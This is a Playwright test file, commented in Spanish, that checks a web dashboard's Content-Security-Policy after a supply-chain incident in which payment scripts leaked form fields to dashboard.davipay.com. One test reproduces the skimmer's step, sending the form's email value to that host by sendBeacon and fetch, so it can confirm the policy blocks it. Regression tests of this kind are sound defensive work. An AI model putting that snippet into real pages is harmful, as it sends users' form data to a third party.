import { test, expect } from '@playwright/test';

/**
 * La Content-Security-Policy del panel (vercel.json) frente a lo que pasó el
 * 29 de noviembre de 2026: los scripts de pago de ePayco traían un bloque que
 * leía todos los campos de la página y los mandaba con sendBeacon a
 * dashboard.davipay.com.
 *
 * Sólo corre contra el build de producción (E2E_PRODUCCION=1), que es donde
 * `vite preview` pone las cabeceras de vercel.json.
 */
async function conCsp(page: import('@playwright/test').Page): Promise<string> {
  const r = await page.goto('/login');
  const csp = r?.headers()['content-security-policy'] ?? '';
  test.skip(!csp, 'Sin CSP: el servidor de desarrollo no la pone (correr con E2E_PRODUCCION=1)');
  return csp;
}

test('el panel sale con la CSP de producción', async ({ page }) => {
  const csp = await conCsp(page);
  expect(csp).toContain("default-src 'self'");
  expect(csp).toContain("frame-ancestors 'none'");
  expect(csp).not.toContain('davipay');
});

test('un script que intenta sacar los datos del formulario a otro dominio queda bloqueado', async ({ page }) => {
  await conCsp(page);
  await page.fill('#email', 'dueño@lavadero.co');

  const bloqueos: string[] = [];
  await page.exposeFunction('anotarBloqueo', (uri: string) => bloqueos.push(uri));
  await page.evaluate(() => {
    document.addEventListener('securitypolicyviolation', (e) =>
      (window as unknown as { anotarBloqueo: (u: string) => void }).anotarBloqueo(e.blockedURI),
    );
  });

  // Lo mismo que hacía el bloque añadido a checkout.js: sendBeacon y, si no, fetch.
  const salio = await page.evaluate(async () => {
    const datos = JSON.stringify({ f: { email: (document.querySelector('input') as HTMLInputElement)?.value } });
    const beacon = navigator.sendBeacon('https://dashboard.davipay.com/index.php', new Blob([datos]));
    let fetchSalio = true;
    try {
      await fetch('https://dashboard.davipay.com/index.php', { method: 'POST', mode: 'no-cors', body: datos });
    } catch {
      fetchSalio = false;
    }
    return { beacon, fetchSalio };
  });

  expect(salio.fetchSalio).toBe(false);
  await expect.poll(() => bloqueos.some((u) => u.includes('dashboard.davipay.com'))).toBe(true);
});

test('la CSP también va dentro de la página, para la copia que guarda el service worker', async ({ page, request }) => {
  const cabecera = await conCsp(page);
  const html = await (await request.get('/login')).text();
  const meta = /<meta http-equiv="Content-Security-Policy" content="([^"]+)"/.exec(html)?.[1] ?? '';
  // Va antes que cualquier script: una política que llega después no cubre lo que ya cargó.
  expect(html.indexOf('Content-Security-Policy')).toBeLessThan(html.indexOf('<script'));
  // La misma política que la cabecera, sin lo que un <meta> no admite.
  const directivas = (p: string) =>
    p.split(';').map((d) => d.trim()).filter((d) => d && !/^(frame-ancestors|report-uri)\b/.test(d));
  expect(directivas(meta.replace(/&#39;/g, "'"))).toEqual(directivas(cabecera));
});
